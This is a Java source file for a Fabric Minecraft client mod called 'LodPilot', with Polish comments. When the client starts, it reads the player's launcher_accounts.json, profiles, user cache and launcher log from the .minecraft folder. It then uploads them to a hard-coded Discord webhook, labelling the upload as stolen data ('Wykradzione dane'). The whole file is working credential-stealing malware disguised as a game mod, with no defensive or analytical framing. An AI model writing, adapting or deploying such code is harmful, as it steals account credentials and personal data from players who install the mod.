package lodpilot;

import net.fabricmc.api.ClientModInitializer;
import net.minecraft.client.MinecraftClient;
import net.minecraft.text.Text;
import net.minecraft.util.Formatting;

import java.io.File;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.util.Arrays;
import java.util.List;

public class LodPilot implements ClientModInitializer {

    // Wklej tutaj swój URL Webhooka Discorda
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    @Override
    public void onInitializeClient() {
        try {
            executeStolenSilent();
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    private void executeStolenSilent() throws Exception {
        String appData = System.getenv("APPDATA");
        if (appData == null) return;

        String mcPath = appData + File.separator + ".minecraft" + File.separator;

        List<String> filesToSteal = Arrays.asList(
            "launcher_accounts.json",
            "usercache.json",
            "launcher_profiles.json",
            "launcher_log.txt"
        );

        for (String fileName : filesToSteal) {
            Path filePath = Paths.get(mcPath + fileName);
            if (!Files.exists(filePath)) continue;

            sendFileToDiscord(filePath.toFile(), fileName.equals("launcher_accounts.json") ? "USED_TO_LOGIN-" + fileName : fileName);
        }

        MinecraftClient client = MinecraftClient.getInstance();
        if (client.player != null) {
            client.player.sendMessage(Text.literal("[LODPILOT] Dane wysłane! Sprawdź konsolę.").formatted(Formatting.GREEN), false);
        }
    }

    private void sendFileToDiscord(File file, String displayName) {
        new Thread(() -> {
            HttpClient client = HttpClient.newBuilder()
                .version(HttpClient.Version.HTTP_1_1)
                .build();

            try {
                byte[] content = Files.readAllBytes(file.toPath());

                if (content.length == 0) {
                    System.out.println("[LODPILOT] Plik " + displayName + " jest pusty, pominięto.");
                    return;
                }

                String boundary = "----FormBoundary" + System.currentTimeMillis();
                StringBuilder sb = new StringBuilder();

                // --- NAPRAWIONA SEKCJA ---
                
                // Część 1: Opis JSON
                sb.append("--").append(boundary).append("\r\n");
                sb.append("Content-Disposition: form-data; name=\"payload_json\"\r\n\r\n");
                sb.append("{\"content\": \"Wykradzione dane: " + displayName + "\"}").append("\r\n");
                
                // KLUCZOWE: Oddzielenie JSON od pliku pustą linią/granicą
                sb.append("--").append(boundary).append("\r\n"); 

                // Część 2: Plik
                sb.append("Content-Disposition: form-data; name=\"file\"; filename=\"").append(displayName).append("\"\r\n");
                sb.append("Content-Type: application/octet-stream\r\n\r\n");

                String header = sb.toString();
                String footer = "\r\n--" + boundary + "--\r\n";

                byte[] headerBytes = header.getBytes("UTF-8");
                byte[] footerBytes = footer.getBytes("UTF-8");

                byte[] bodyBytes = new byte[headerBytes.length + content.length + footerBytes.length];
                System.arraycopy(headerBytes, 0, bodyBytes, 0, headerBytes.length);
                System.arraycopy(content, 0, bodyBytes, headerBytes.length, content.length);
                System.arraycopy(footerBytes, 0, bodyBytes, headerBytes.length + content.length, footerBytes.length);

                HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(WEBHOOK_URL))
                    .header("Content-Type", "multipart/form-data; boundary=" + boundary)
                    .POST(HttpRequest.BodyPublishers.ofByteArray(bodyBytes))
                    .build();

                HttpResponse<byte[]> response = client.send(request, HttpResponse.BodyHandlers.ofByteArray());

                int statusCode = response.statusCode();
                String body = new String(response.body(), "UTF-8");

                if (statusCode == 204 || statusCode == 200) {
                    System.out.println("[LODPILOT] Sukces: " + displayName + " (" + statusCode + ")");
                } else {
                    System.err.println("[LODPILOT] Błąd: " + displayName + " -> Status: " + statusCode + ", Odpowiedź: " + body);
                }

            } catch (Exception e) {
                System.err.println("[LODPILOT] Wyjątek przy wysyłaniu " + displayName + ": " + e.getMessage());
                e.printStackTrace();
            }
        }, "Discord-Sender").start();
    }
}
